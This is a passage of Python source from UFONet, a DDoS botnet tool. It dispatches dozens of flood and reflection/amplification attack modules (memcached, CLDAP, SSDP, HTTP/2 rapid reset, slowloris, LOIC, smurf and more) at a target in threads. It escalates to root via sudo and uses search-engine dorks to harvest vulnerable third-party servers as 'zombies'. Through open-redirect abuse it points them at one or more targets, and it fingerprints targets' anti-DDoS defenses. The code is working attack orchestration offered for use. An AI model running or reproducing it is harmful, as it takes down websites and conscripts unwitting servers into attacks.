                print("[Error] [AI] No Extra(s) attack provided. -m requires at least one mod -> [Aborting!]\n")
                print("[Info] [AI] Example: python3 ufonet -m 'http://target.com' --loic 50 --memcached 50\n")
                print("[Info] [AI] For the full list: python3 ufonet --help\n")
                sys.exit(2)
        from core._botnet import load_botnet_file as _has_real_targets
        def _has_real(path):
            entries, empty, all_ph = _has_real_targets(path)
            return entries and not empty and not all_ph
        # check EUID + dispatch for v2.0 raw-socket attack mods (root required, target via -a or -m)
        _v2_raw = [
            ('memcached', options.memcached, 'MEMCACHED', MEMCACHED),
            ('chargen',   options.chargen,   'CHARGEN',   CHARGEN),
            ('cldap',     options.cldap,     'CLDAP',     CLDAP),
            ('ssdp',      options.ssdp,      'SSDP',      SSDP),
            ('qotd',      options.qotd,      'QOTD',      QOTD),
            ('tftp',      options.tftp,      'TFTP',      TFTP),
            ('wsdisco',   options.wsdisco,   'WSDISCO',   WSDISCO),
            ('coap',      options.coap,      'COAP',      COAP),
            ('mssql',     options.mssql,     'MSSQL',     MSSQL),
            ('middlebox', options.middlebox, 'MIDDLEBOX', MIDDLEBOX),
            ('finflood',  options.finflood,  'FINFLOOD',  FINFLOOD),
            ('sackpanic', options.sackpanic, 'SACKPANIC', SACKPANIC),
            ('getbulk',   options.getbulk,   'GETBULK',   GETBULK),
            ('arms',      options.arms,      'ARMS',      ARMS),
            ('plex',      options.plex,      'PLEX',      PLEX),
            ('netbios',   options.netbios,   'NETBIOS',   NETBIOS),
            ('ripv1',     options.ripv1,     'RIPV1',     RIPV1),
        ]
        for _flag, _val, _label, _ in _v2_raw:
            if _val:
                if self.checkeuid() != 0:
                    print("[Info] [AI] [Control] [" + _label + "] (--" + _flag + ") not started as root...\n")
                    try:
                        args = ['sudo', sys.executable] + sys.argv
                        os.execvpe('sudo', args, os.environ)
                    except:
                        pass
        _v2_raw_files = {
            'memcached': 'botnet/memcached.txt', 'chargen': 'botnet/chargen.txt',
            'cldap': 'botnet/cldap.txt', 'ssdp': 'botnet/ssdp.txt',
            'qotd': 'botnet/qotd.txt', 'tftp': 'botnet/tftp.txt',
            'wsdisco': 'botnet/wsdisco.txt', 'coap': 'botnet/coap.txt',
            'mssql': 'botnet/mssql.txt', 'middlebox': 'botnet/middlebox.txt',
            'arms': 'botnet/arms.txt', 'plex': 'botnet/plex.txt',
            'netbios': 'botnet/netbios.txt', 'ripv1': 'botnet/ripv1.txt',
            'finflood': None,
            'sackpanic': None,
            'getbulk': 'botnet/snmp.txt',
        }
        _v2_threads = []
        for _flag, _val, _label, _cls in _v2_raw:
            if _val and _attack_target:
                try:
                    _rounds = int(_val)
                except (TypeError, ValueError):
                    _rounds = 101
                if _rounds < 1:
                    continue  # '--memcached 0' means OFF (was: silently 101 rounds)
                _file = _v2_raw_files.get(_flag)
                if _file and not _has_real(_file):
                    _mods_skipped.append(_flag)
                    _cls().attacking(_attack_target, _rounds)
                    continue
                _mods_fired.append(_flag)
                if not _banner_shown:
                    self.banner()
                    _banner_shown = True
                _inst = _cls()
                _t = threading.Thread(
                    target=self._weapon_thread(_label, lambda i=_inst: i.attacking(_attack_target, _rounds)))
                _t.daemon = True
                _t.start()
                _v2_threads.append((_flag, _t))

        # v2.0 HTTP/TCP mods that do NOT need root (sockets, not raw)
        _v2_http = [
            ('rapidreset', options.rapidreset, 'RAPIDRESET', RAPIDRESET),
            ('slowread',   options.slowread,   'SLOWREAD',   SLOWREAD),
            ('goldeneye',  options.goldeneye,  'GOLDENEYE',  GOLDENEYE),
            ('rudy',       options.rudy,       'RUDY',      RUDY),
            ('pipeline',   options.pipeline,   'PIPELINE',  PIPELINE),
        ]
        for _flag, _val, _label, _cls in _v2_http:
            if _val and _attack_target:
                try:
                    _rounds = int(_val)
                except (TypeError, ValueError):
                    _rounds = 101
                if _rounds < 1:
                    continue  # '--rudy 0' means OFF (was: silently 101 rounds)
                if not _banner_shown:
                    self.banner()
                    _banner_shown = True
                _inst = _cls()
                if _label == 'GOLDENEYE':
                    _fn = lambda i=_inst: i.attacking(_attack_target, _rounds, options.proxy)
                else:
                    _fn = lambda i=_inst: i.attacking(_attack_target, _rounds)
                _t = threading.Thread(target=self._weapon_thread(_label, _fn))
                _t.daemon = True
                _t.start()
                _v2_threads.append((_flag, _t))
                _mods_fired.append(_flag)

        _legacy_extras = [
            ('loic',     options.loic,     LOIC,     'http_with_proxy'),
            ('loris',    options.loris,    LORIS,    'http'),
            ('ufosyn',   options.ufosyn,   UFOSYN,   'raw_with_port'),
            ('spray',    options.spray,    SPRAY,    'raw_with_port'),
            ('smurf',    options.smurf,    SMURF,    'raw_with_port'),
            ('fraggle',  options.fraggle,  FRAGGLE,  'raw_with_port'),
            ('xmas',     options.xmas,     XMAS,     'raw_with_port'),
            ('ufoack',   options.ufoack,   UFOACK,   'raw_with_port'),
            ('uforst',   options.uforst,   UFORST,   'raw_with_port'),
            ('droper',   options.droper,   DROPER,   'raw_with_port'),
            ('overlap',  options.overlap,  OVERLAP,  'raw_with_port'),
            ('pinger',   options.pinger,   PINGER,   'raw_with_port'),
            ('ufoudp',   options.ufoudp,   UFOUDP,   'raw_with_port'),
            ('nuke',     options.nuke,     NUKE,     'raw_simple'),
            ('tachyon',  options.tachyon,  TACHYON,  'raw_simple'),
            ('monlist',  options.monlist,  MONLIST,  'raw_simple'),
            ('sniper',   options.sniper,   SNIPER,   'raw_simple'),
        ]
        _legacy_fired = False
        _legacy_threads = []
        _legacy_labels = []
        for _flag, _val, _cls, _kind in _legacy_extras:
            if not _val or not _attack_target:
                continue
            try:
                _rounds = int(_val)
            except (TypeError, ValueError):
                _rounds = 101
            if _rounds < 1:
                continue  # '--loic 0' means OFF (was: silently 101 rounds)
            if not _legacy_fired:
                if not _banner_shown:
                    self.banner()
                    _banner_shown = True
                _legacy_fired = True
            _inst = _cls()
            if _kind == 'http_with_proxy':
                _fn = lambda i=_inst: i.attacking(_attack_target, _rounds, options.proxy)
            else:
                _fn = lambda i=_inst: i.attacking(_attack_target, _rounds)
            _t = threading.Thread(target=self._weapon_thread(_flag.upper(), _fn))
            _t.daemon = True
            _t.start()
            _legacy_threads.append(_t)
            _legacy_labels.append(_flag)
            setattr(options, _flag, None)
        _all_threads = list(_v2_threads) + [(_legacy_labels[_i], _t) for _i, _t in enumerate(_legacy_threads)]
        _legacy_deadline = time.time() + 30
        for _flag, _t in _all_threads:
            _remaining = max(0.1, _legacy_deadline - time.time())
            _t.join(timeout=_remaining)
        _still_alive = [_flag for _flag, _t in _all_threads if _t.is_alive()]
        _mods_fired = [_f for _f in _mods_fired if _f not in _still_alive]
        if _mod_target:
            print("\n" + '='*55)
            print("[Info] [AI] Mod-only mode summary -> [-m " + str(_mod_target) + "]")
            print('='*55)
            print("[Info] [AI] target  : " + str(_mod_target))
            if _mods_fired:
                print("[Info] [AI] fired   : " + ", ".join(_mods_fired))
            if _legacy_fired:
                _done = [l for l in _legacy_labels if l not in _still_alive]
                if _done:
                    print("[Info] [AI] legacy  : " + ", ".join(_done) + " -> [DONE]")
                if _still_alive:
                    print("[Info] [AI] running : " + ", ".join(_still_alive) + " -> [persistent connections; cut after summary]")
            if _mods_skipped:
                print("[Info] [AI] skipped : " + ", ".join(_mods_skipped) + " -> [empty botnet file or placeholders only]")
            if not _mods_fired and not _legacy_fired:
                print("[Info] [AI] result  : no mod fired -> [check Extra(s) values and botnet/*.txt files]")
            print('='*55 + "\n")
            sys.stdout.flush()
            os._exit(0)
        if _zombie_thread_started:
            _zombie_thread.join(timeout=600)
            if _zombie_thread.is_alive():
                print("[Info] [AI] zombie attack still running (long-tail) -> [exiting after summary]")
            sys.stdout.flush()
            os._exit(0)
        if _legacy_fired and not (options.target or options.search or options.dorks or options.autosearch or options.target_list or options.testall or options.testoffline or options.test or options.attackme):
            return

        # search for [Zombies] on search engines results (dorking)
        if options.search:
            zombies = []
            if options.engine:
                engine = options.engine
            else:
                engine = "duck" # default search engine
            try:
                self.banner()
                if not os.path.exists(self.humans_file) == True:
                    f = open(self.humans_file, 'w')
                    f.close()
                lf = open(self.humans_file, 'r')
                restored = lf.readlines()
                zombies_restored = len(restored)
                lf.close()
                lz = open(self.zombies_file, 'r')
                zombies_army = lz.readlines()
                for zombie in zombies_army:
                    zombies.append(zombie) # add zombies from army to the zombies pool
                lz.close()
                if len(restored) > 0:
                    print("\n[Info] [AI] You have [" + str(len(restored)) + " possible zombies] stored from a previous search...\n")
                    if not self.options.forceyes:
                        backup_reply = input("[AI] Do you want to resume it? (NOTE: If not, this DATA will be REMOVED) (Y/n)\n")
                        print('-'*25)
                    else:
                        backup_reply = "Y"
                    if backup_reply == "n" or backup_reply == "N":
                        print("\n[Info] [AI] Removing data stored and starting a new search...\n")
                        os.remove(self.humans_file)
                        zombies_restored = 0 # flush zombies restored
                        print('-'*25 + "\n")
                    else:
                        print("\n[Info] [AI] Restoring data and starting a new search...\n")
                        print('-'*25 + "\n")
                        for zombie in restored:
                            zombies.append(zombie) # add previous data to zombies pool
                if options.allengines:
                    if options.ex_engine: # exclude some search engines manually
                        exclude = options.ex_engine.split(",")
                        for ex in exclude:
                            ex = ex.lower()
                            if ex in self.search_engines:
                                if len(self.search_engines) == 1: # at least one should make it
                                    pass
                                else:
                                    self.search_engines.remove(ex)
                    for e in self.search_engines:
                        engine = e
                        print('='*44)
                        print(("\n[AI] Searching for zombies using: "+engine+'\n'))
                        print('='*44 + '\n')
                        self.options.engine = engine
                        try:
                            zombies_chain = self.search_zombies(dork='', zombies_found=zombies)
                            if zombies_chain != None:
                                for zombie in zombies_chain:
                                    if zombie not in zombies: # evade possible repetitions
                                        zombies.append(zombie)
                        except:
                            if zombies: # backup all new zombies found to file in case of exception
                                for zombie in zombies:
                                    if zombie+os.linesep not in restored: # only append new zombies found
                                        with open(self.humans_file, "a") as f:
                                            f.write(str(zombie+os.linesep))
                else:
                    if restored:
                        print('='*44)
                    print(("\n[AI] Searching for zombies using: "+engine+"\n"))
                    print('='*44 + '\n')
                    if restored: # from restored file
                        try:
                            zombies_chain = self.search_zombies(dork='', zombies_found=zombies)
                            if zombies_chain != None:
                                for zombie in zombies_chain:
                                    if zombie not in zombies: # evade possible repetitions
                                        zombies.append(zombie)
                        except:
                            if zombies: # backup all new zombies found to file in case of exception
                                for zombie in zombies:
                                    if zombie+os.linesep not in restored: # only append new zombies found
                                        with open(self.humans_file, "a") as f:
                                            f.write(str(zombie+os.linesep))
                    else:
                        try:
                            zombies = self.search_zombies(dork='', zombies_found=zombies)
                        except:
                            if zombies: # backup all new zombies found to file in case of exception
                                for zombie in zombies:
                                    if zombie+os.linesep not in restored: # only append new zombies found
                                        with open(self.humans_file, "a") as f:
                                            f.write(str(zombie+os.linesep))
                total_restored = zombies_restored
                new_zombies = 0 # new zombies counter
                f = open(self.zombies_file, 'r')
                zz = f.readlines()
                f.close()
                zombies_found = []
                for z in zombies:
                    if z.endswith(os.linesep):
                        z = z.replace(os.linesep, "")
                    if z not in zz and z+os.linesep not in zz:
                        new_zombies = new_zombies + 1
                        zombies_found.append(z)
                print('='*62)
                print("\n- Victims found:", len(zombies_found), "\n")
                print("    - Restored:", total_restored)
                print("    - Dorked:", abs(len(zombies_found) - total_restored), "\n")
                print('-'*32)
                print("\n- NEW possible zombies (NOT present in your army):", new_zombies, "\n")
                print('='*62 + '\n')
                if len(zombies) > 0:
                    if not self.options.forceyes:
                        check_backup_reply = input("[AI] Do you want to save the results for a future search? (Y/n)\n")
                        print('-'*25)
                    else:
                        check_backup_reply = "Y"
                    if check_backup_reply == "n" or check_backup_reply == "N":
                        if os.path.isfile(self.humans_file): 
                            os.remove(self.humans_file) # remove search backup file (keeping love from shadows!)
                        print("\n[Info] [AI] Temporal data correctly removed...\n")
                    else:
                        with open(self.humans_file, "w") as f:
                            for z in zombies_found:
                                if z.endswith(os.linesep):
                                    z = z.replace(os.linesep, "")
                                if z not in zz or z+os.linesep not in zz:
                                    f.write(z+os.linesep)
                        f.close()
                        print("\n[Info] [AI] Correctly saved at: 'botnet/humans.txt'\n")
                    print('-'*25 + "\n")
                if new_zombies and new_zombies > 0:
                    if not self.options.forceyes:
                        check_url_link_reply = input("[AI] Do you want to check if NEW possible zombies are valid? (Y/n)\n")
                        print('-'*25 + "\n")
                    else:
                        check_url_link_reply = "Y"
                    if check_url_link_reply == "n" or check_url_link_reply == "N":
                        print("[AI] "+self.exit_msg+"\n")
                        pass
                    else:
                        print("\n" + '='*44)
                        test = self.testing(zombies_found)
                else:
                    print("[Info] [AI] NOT any NEW possible zombies found -> [Exiting!]\n")
            except Exception:
                print(("\n[Error] [AI] Something wrong searching using: "+engine+"\n"))
                if DEBUG == True:
                    traceback.print_exc()

        # search for [Zombies] from a list of [Dorks]
        if options.dorks:
            if options.engine:
                engine = options.engine
            else:
                engine = "duck" # default search engine
            try:
                dorks = self.extract_dorks()
                if not dorks:
                    return
                zombies = []
                self.banner()
                if not os.path.exists(self.humans_file) == True:
                    f = open(self.humans_file, 'w')
                    f.close()
                lf = open(self.humans_file, 'r')
                restored = lf.readlines()
                zombies_restored = len(restored)
                lf.close()
                lz = open(self.zombies_file, 'r')
                zombies_army = lz.readlines()
                for zombie in zombies_army:
                    zombies.append(zombie) # add zombies from army to the zombies pool
                lz.close()
                if len(restored) > 0:
                    print("\n[Info] [AI] You have [" + str(len(restored)) + " possible zombies] stored from a previous search...\n")
                    if not self.options.forceyes:
                        backup_reply = input("[AI] Do you want to resume it? (NOTE: If not, this DATA will be REMOVED) (Y/n)\n")
                        print('-'*25)
                    else:
                        backup_reply = "Y"
                    if backup_reply == "n" or backup_reply == "N":
                        print("\n[Info] [AI] Removing data stored and starting a new search...\n")
                        os.remove(self.humans_file)
                        zombies_restored = 0 # flush zombies restored
                        print('-'*25 + "\n")
                    else:
                        print("\n[Info] [AI] Restoring data and starting a new search...\n")
                        print('-'*25 + "\n")
                        for zombie in restored:
                            zombies.append(zombie) # add previous data to zombies pool
                total_restored = zombies_restored
                if options.allengines:
                    if options.ex_engine: # exclude some search engines manually
                        exclude = options.ex_engine.split(",")
                        for ex in exclude:
                            ex = ex.lower()
                            if ex in self.search_engines:
                                if len(self.search_engines) == 1: # at least one should make it
                                    pass
                                else:
                                    self.search_engines.remove(ex)
                    for e in self.search_engines:
                        engine = e
                        print('='*44)
                        print(("\n[AI] Searching for zombies using: ["+engine+ "] from a list of [Dorks]\n"))
                        print('='*44 + '\n')
                        self.options.engine = engine
                        for dork in dorks:
                            print('='*22)
                            print("Dork:", dork)
                            print('='*22 + '\n')
                            try:
                                dorked_zombies = self.search_zombies(dork, zombies) # AI mode
                                for zombie in dorked_zombies:
                                    if zombie not in zombies: # evade repetitions for zombies found
                                        zombies.append(zombie)
                                        if zombie+os.linesep not in restored: # only append new zombies found
                                            with open(self.humans_file, "a") as f:
                                                f.write(str(zombie+os.linesep))
                                            f.close()
                            except:
                                if zombies: # backup new zombies found on exception
                                    for zombie in zombies:
                                        if zombie+os.linesep not in restored: # only append new zombies found
                                            with open(self.humans_file, "a") as f:
                                                f.write(str(zombie+os.linesep))
                                            f.close()
                else:
                    if restored:
                        print('='*44)
                    print(("\n[AI] Searching for zombies using: ["+ engine+ "] from a list of [Dorks]\n"))
                    print('='*44 + '\n')
                    for dork in dorks:
                        print('='*22)
                        print("Dork:", dork)
                        print('='*22 + '\n')
                        try:
                            dorked_zombies = self.search_zombies(dork, zombies) # AI mode
                            if dorked_zombies != None:
                                for zombie in dorked_zombies:
                                    if zombie not in zombies: # evade repetitions for zombies found
                                        zombies.append(zombie)
                        except:
                            if zombies: # backup new zombies found on exception
                                for zombie in zombies:
                                    if zombie+os.linesep not in restored: # only append new zombies found
                                        with open(self.humans_file, "a") as f:
                                            f.write(str(zombie+os.linesep))
                                        f.close()
                new_zombies = 0 # new zombies counter
                f = open(self.zombies_file, 'r')
                zz = f.readlines()
                f.close()
                zombies_found = []
                for z in zombies:
                    if z.endswith(os.linesep):
                        z = z.replace(os.linesep, "")
                    if z not in zz and z+os.linesep not in zz:
                        new_zombies = new_zombies + 1
                        zombies_found.append(z)
                print('='*62)
                print("\n- Victims found:", len(zombies_found), "\n")
                print("    - Restored:", total_restored)
                print("    - Dorked:", len(zombies_found) - total_restored, "\n")
                print('-'*32)
                print("\n- NEW possible zombies (NOT present in your army):", new_zombies, "\n")
                print('='*62 + '\n')
                if len(zombies_found) > 0:
                    if not self.options.forceyes:
                        check_backup_reply = input("[AI] Do you want to save the results for a future search? (Y/n)\n")
                        print('-'*25)
                    else:
                        check_backup_reply = "Y"
                    if check_backup_reply == "n" or check_backup_reply == "N":
                        if os.path.isfile(self.humans_file):
                            os.remove(self.humans_file) # remove search backup file (keeping love from shadows!)
                        print("\n[Info] [AI] Temporal data correctly removed...\n")
                    else:
                        with open(self.humans_file, "w") as f:
                            for z in zombies_found:
                                if z.endswith(os.linesep):
                                    z = z.replace(os.linesep, "")
                                if z not in zz or z+os.linesep not in zz:
                                    f.write(z+os.linesep)
                        f.close()
                        print("\n[Info] [AI] Correctly saved at: 'botnet/humans.txt'\n")
                    print('-'*25 + "\n")
                if new_zombies and new_zombies > 0:
                    if not self.options.forceyes:
                        check_url_link_reply = input("[AI] Do you want to check if NEW possible zombies are valid? (Y/n)\n")
                        print('-'*25 + "\n")
                    else:
                        check_url_link_reply = "Y"
                    if check_url_link_reply == "n" or check_url_link_reply == "N":
                        print("[AI] "+self.exit_msg+"\n")
                        pass
                    else:
                        print("\n" + '='*44)
                        test = self.testing(zombies_found)
                else:
                    print("[Info] [AI] NOT any NEW possible zombies found! -> [Exiting!]\n")
            except Exception:
                print(("\n[Error] [AI] Something wrong searching using: "+engine+"\n"))

        # auto-search for [Zombies] (dorks+all_engines+time -> to discover max new zombies)
        if options.autosearch:
            try:
                dorks = self.extract_dorks()
            except:
                print("\n[Info] [AI] Not any dork present at: 'botnet/dorks.txt' -> [Aborting!]\n")
                return
            engines_list = list(self.search_engines)
            if options.engine:
                sel = options.engine.lower()
                if sel in engines_list:
                    engines_list = [sel]
                else:
                    print("\n[Info] [AI] Search engine '"+str(options.engine)+"' not supported -> [Using all engines!]\n")
            if options.ex_engine:
                for ex in options.ex_engine.split(","):
                    ex = ex.lower().strip()
                    if ex in engines_list and len(engines_list) > 1:
                        engines_list.remove(ex)
            stop_flag = False # use a flag to establish an end
            try:
                self.banner()
                print("\n[AI] Searching automatically for [Zombies] (WARNING: this may take several time!)\n") 
                print("[Info] Try to use CTRL+z (on shell) to STOP IT! ;-)\n")
                print('-'*25 + "\n")
                zombies_found = []
                lz = open(self.zombies_file, 'r')
                zombies_army = lz.readlines()
                for zombie in zombies_army:
                    zombies_found.append(zombie) # add zombies from army to the zombies found pool
                lz.close()
                if not os.path.exists(self.humans_file) == True:
                    f = open(self.humans_file, 'w')
                    f.close()
                lf = open(self.humans_file, 'r')
                restored = lf.readlines()
                zombies_restored = len(restored)
                lf.close()
                if len(restored) > 0: 
                    print("[Info] [AI] You have [" + str(len(restored)) + " possible zombies] stored from a previous search...\n")
                    if not self.options.forceyes:
                        backup_reply = input("[AI] Do you want to resume it? (NOTE: If not, this DATA will be REMOVED) (Y/n)\n")
                        print('-'*25)
                    else:
                        backup_reply = "Y"
                    if backup_reply == "n" or backup_reply == "N":
                        print("\n[Info] [AI] Removing data stored and starting a new (auto)search...\n")
                        os.remove(self.humans_file)
                        zombies_restored = 0 # flush zombies restored
                        print('-'*25 + "\n")
                    else:
                        print("\n[Info] [AI] Restoring data and starting a new (auto)search...\n")
                        print('-'*25 + "\n")
                        for zombie in restored:
                            zombies_found.append(zombie) # add previous data to zombies found pool
                total_restored = zombies_restored
                while stop_flag == False:
                    if not os.path.exists(self.humans_file) == True:
                        f = open(self.humans_file, 'w')
                        f.close()
                    lf = open(self.humans_file, 'r') # read it on each iteration to update changes
                    restored = lf.readlines()
                    lf.close()
                    zombies_restored = len(restored)
                    for e in list(engines_list):
                        zombies_counter = 0 # use it also as (engine) flag
                        engine = e
                        self.options.engine = engine
                        print('='*44 + '\n')
                        print(("[AI] Searching for zombies using: "+engine+'\n'))
                        print('='*44 + '\n')
                        for dork in dorks:
                            print('='*22)
                            print("Dork:", dork)
                            print('='*22 + '\n')
                            try:
                                dorked_zombies = self.search_zombies(dork, zombies_found) # AI mode
                                if dorked_zombies is None:
                                    break
                                for zombie in dorked_zombies:
                                    if zombie not in zombies_found: # evade repetitions for zombies found
                                        zombies_found.append(zombie)
                                        if zombie+os.linesep not in restored: # only append new zombies found
                                            with open(self.humans_file, "a") as f:
                                                f.write(str(zombie+os.linesep))
                                            f.close()
                                        zombies_counter = zombies_counter + 1
                            except:
                                if zombies_found: # backup new zombies found on exception
                                    for zombie in zombies_found:
                                        if zombie+os.linesep not in restored: # only append new zombies found
                                            with open(self.humans_file, "a") as f:
                                                f.write(str(zombie+os.linesep))
                                            f.close()
                        if zombies_counter == 0:
                            print("[Info] [AI] NOT more NEW victims found (by the moment) using: "+engine+" -> [Discarding!]\n")
                            print('-'*25 + "\n")
                            engines_list.remove(engine) # remove not more results engine from search engines list
                            if not engines_list: # if search engines empty, call return-exit routine
                                print("[Info] [AI] Search engines aren't providing more results -> [Exiting!]\n")
                                print('-'*25 + "\n")
                                stop_flag = True # exit flag up
                new_zombies = 0 # new zombies counter
                f = open(self.zombies_file, 'r')
                zz = f.readlines()
                f.close()
                all_zombies_found = []
                for z in zombies_found:
                    if z.endswith(os.linesep):
                        z = z.replace(os.linesep, "")
                    if z not in zz and z+os.linesep not in zz:
                        new_zombies = new_zombies + 1
                        all_zombies_found.append(z)
                print('='*62)
                print("\n- Victims found:", len(all_zombies_found), "\n")
                print("    - Restored:", total_restored)
                print("    - Dorked:", len(all_zombies_found) - total_restored, "\n")
                print('-'*32)
                print("\n- NEW possible zombies (NOT present in your army):", new_zombies, "\n")
                print('='*62 + '\n')
                if len(zombies_found) > 0:
                    if not self.options.forceyes:
                        check_backup_reply = input("[AI] Do you want to save the results for a future search? (Y/n)\n")
                        print('-'*25)
                    else:
                        check_backup_reply = "Y"
                    if check_backup_reply == "n" or check_backup_reply == "N":
                        if os.path.isfile(self.humans_file):
                            os.remove(self.humans_file) # remove search backup file (keeping love from shadows!)
                        print("\n[Info] [AI] Temporal data correctly removed...\n")
                    else:
                        with open(self.humans_file, "w") as f:
                            for z in all_zombies_found:
                                if z.endswith(os.linesep):
                                    z = z.replace(os.linesep, "")
                                if z not in zz or z+os.linesep not in zz:
                                    f.write(z+os.linesep)
                        f.close()
                        print("\n[Info] [AI] Correctly saved at: 'botnet/humans.txt'\n")
                    print('-'*25 + "\n")
                if new_zombies and new_zombies > 0:
                    if not self.options.forceyes:
                        check_url_link_reply = input("[AI] Do you want to check if NEW possible zombies are valid? (Y/n)\n")
                        print('-'*25 + "\n")
                    else:
                        check_url_link_reply = "Y"
                    if check_url_link_reply == "n" or check_url_link_reply == "N":
                        print("[AI] "+self.exit_msg+"\n")
                        pass
                    else:
                        print("\n" + '='*44)
                        test = self.testing(all_zombies_found)
                else:
                    print("[Info] [AI] NOT any NEW possible zombies found! -> [Exiting!]\n")
            except Exception:
                print ("[Error] [AI] Something wrong (auto)searching...\n")

        # test web 'zombie' servers -> show statistics
        if options.test: 
            try:
                self.banner()
                zombies = self.extract_zombies()
                if not zombies:
                    return
                test = self.testing(zombies)
                self.update_missions_stats() # update mothership missions stats
            except Exception:
                print ("\n[Error] [AI] Something wrong testing!\n")
                if DEBUG == True:
                    traceback.print_exc()

        # test XML-'rpc' pingback vulnerable servers -> update list
        if options.testrpc:
            try:
                self.banner()
                rpcs = self.extract_rpcs()
                if not rpcs:
                    return
                testrpc = self.testing_rpcs(rpcs)
                self.update_missions_stats() # update mothership missions stats
            except Exception:
                print ("\n[Error] [AI] Something wrong testing X-RPCs!\n")
                if DEBUG == True:
                    traceback.print_exc()

        # check botnet searching for zombies offline
        if options.testoffline:
            try:
                self.banner()
                testbotnet = self.testing_offline()
                self.update_missions_stats() # update mothership missions stats
            except Exception:
                print ("\n[Error] [AI] Something wrong checking for offline [Zombies]!\n")
                if DEBUG == True:
                    traceback.print_exc()

        # check ALL botnet status
        if options.testall:
            try:
                self.banner()
                test_all_botnet = self.testing_all()
                self.update_missions_stats() # update mothership missions stats
            except Exception:
                print ("\n[Error] [AI] Something wrong testing ALL botnet status!\n")
                if DEBUG == True:
                    traceback.print_exc()

        # attack target -> exploit Open Redirect massively and conduct vulnerable servers to a single target
        if options.target:
            try:
                self.banner()
                from core._botnet import is_placeholder as _is_ph
                zombies = self.extract_zombies() or []
                zombies = [z for z in zombies if not _is_ph(z)]
                if not zombies:
                    print("\n[Error] [AI] No real zombies in botnet/zombies.txt (file empty or only placeholders).")
                    print("[Info] [AI] Populate it first: ./ufonet -s 'page.php?url='  (or --auto-search / --sd botnet/dorks.txt)")
                    print("[Info] [AI] -> [Aborting!]\n")
                    sys.stdout.flush()
                    os._exit(0)
                options.target = self.parse_url_encoding(options.target) # parse for proper url encoding
                attack = self.attacking(zombies, options.target)
                self.update_missions_stats() # update mothership missions stats
                sys.stdout.flush()
                os._exit(0)
            except Exception:
                print ("\n[Error] [AI] Something wrong attacking!\n")
                if DEBUG == True:
                    traceback.print_exc()
                sys.stdout.flush()
                os._exit(1)

        # attack a list of targets -> exploit Open Redirect massively and conduct vulnerable servers to multiple targets
        if options.target_list:
            try:
                self.banner()
                zombies = self.extract_zombies()
                if not zombies:
                    return
                targets = self.extract_target_list()
                if not targets:
                    print("\n[Error] [AI] You haven't any valid [Target] to be extracted from: "+str(options.target_list)+" -> [Exiting!]\n")
                    return
                self.options.forceyes = True # force-yes ON!
                self.num_target_list = 0
                print("\n[AI] Checking integrity of targets...\n")
                for t in targets: # start of code block dedicated to: Guido van Rossum [23/12/2018]
                    if not t.startswith("http"): # discarded inmediately
                        print("[Info] [AI] [Control] " + str(t) + " -> [Discarding!]")
                        targets.remove(t) # ¿remove? invalid targets
                print("")
                c = 0
                for target in targets:
                    if target == "":
                        c = c + 1
                    else:
                        self.num_target_list = self.num_target_list + 1
                if c == len(targets):
                    print("\n[Error] [AI] You haven't any valid [Target] to be extracted from: "+str(options.target_list)+" -> [Exiting!]\n")
                    return # end of code block dedicated to: Guido van Rossum [23/12/2018]
                else:
                    for target in targets:
                        self.options.target = self.parse_url_encoding(target) # parse for proper url encoding
                        target = self.options.target
                        print('='*55 + "\n")
                        print("[Info] [AI] Aiming: " + str(target) + " -> [OK!]\n")
                        print("="*55)
                        attack = self.attacking(zombies, target)
                        self.update_missions_stats() # update mothership missions stats (each target counts)
            except Exception:
                print ("\n[Error] [AI] Something wrong attacking to multiple targets!\n")
                if DEBUG == True:
                    traceback.print_exc()

        # inspect target -> inspect target's components sizes
        if options.inspect:
            try:
                self.banner()
                print("\n[AI] Inspecting target for local resources... to find the best place to attack... SSssh!\n")
                print('='*22 + '\n')
                self.instance = Inspector(self) # instance main class for inspection operations
                inspection = self.instance.inspecting(options.inspect)
                self.update_missions_stats() # update mothership missions stats
            except Exception as e:
                print ("\n[Error] [AI] Something wrong inspecting... Not any object found!\n")
                if DEBUG == True:
                    traceback.print_exc()
                return #sys.exit(2)

        # abduct target -> examine target's webserver configuration (banner grabbing, anti-ddos, etc.)
        if options.abduction:
            try:
                self.banner()
                print("\n[AI] Abducting target to extract interesting information... Be patient!\n")
                print('='*22 + '\n')
                self.instance = Abductor(self) # instance main class for abduction operations
                abduction = self.instance.abducting(options.abduction)
                self.update_missions_stats() # update mothership missions stats
            except Exception as e:
                print ("\n[Error] [AI] Something wrong abducting... Not any data stream found!\n")
                if DEBUG == True:
                    traceback.print_exc()
                return #sys.exit(2)

        # attack me -> exploit Open Redirect massively and connect all vulnerable servers to master for benchmarking
        if options.attackme:
            self.mothership_id = self.mothership_id[:25] # truncating anti-formats ;-)
            try:
                self.banner()
                print("\n[AI] Ordering [Zombies] to attack you for benchmarking ;-)\n")
                print("[Warning] You are going to reveal your real IP to [Zombies]!\n")
                if not self.options.forceyes:
                    update_reply = input("[AI] Do you want to continue? (Y/n)")
                else:
                    update_reply = "Y"
                if update_reply == "n" or update_reply == "N":
                    print("\n[Info] [AI] [Control] Aborting 'Attack-Me' test... -> [Exiting!]\n")
                    return
                self.mothership_hash = str(random.getrandbits(128)) # generating random evasion hash  
                print("\n[Info] Mothership ID: " + self.mothership_id + "\n[Info] RND: " + self.mothership_hash)
                print("\n[AI] Checking NAT/IP configuration:\n")
                nat = self.check_nat()
                f = open("alien", "w") # generate random alien worker
                f.write(str(self.mothership_hash))
                f.close()
                if self.nat_error_flag == "ON":
                    return
                zombies = self.extract_zombies()
                if not zombies:
                    return
                attackme = self.attackme(zombies)
                self.update_missions_stats() # update mothership missions stats
            except Exception as e:
                print ("\n[Error] [AI] Something wrong redirecting [Zombies] against you...\n")
                if DEBUG == True:
                    traceback.print_exc()
                return #sys.exit(2)

        # check/update for latest stable version
        if options.update:
            self.banner()
            try:
                print("\n[AI] Trying to update automatically to the latest stable version\n")
                Updater() 
            except:
                print("Not any .git repository found!\n")
                print("="*30)
                print("\nTo have working this feature, you should clone UFONet with:\n")
                print("$ git clone %s" % self.GIT_REPOSITORY)
                print("\nAlso you can try this other mirror:\n")
                print("$ git clone %s" % self.GIT_REPOSITORY2 + "\n")

        # launch GUI/Web interface
        if options.web:
            self.create_web_interface()
            return

        # deploy data to share in [/var/www/ufonet]
        if options.deploy:
            self.banner()
            euid = self.checkeuid()
            if euid != 0:
                print("\n[Info] [AI] [Control] [DEPLOY] (--deploy) not started as root...\n")
                try:
                    args = ['sudo', sys.executable] + sys.argv
                    os.execvpe('sudo', args, os.environ)
                except:
                    pass
            try:
                print("\n[AI] Trying to deploy data to share in: '"+self.warping_path+"'\n")
                np = r''+self.warping_path+'' 
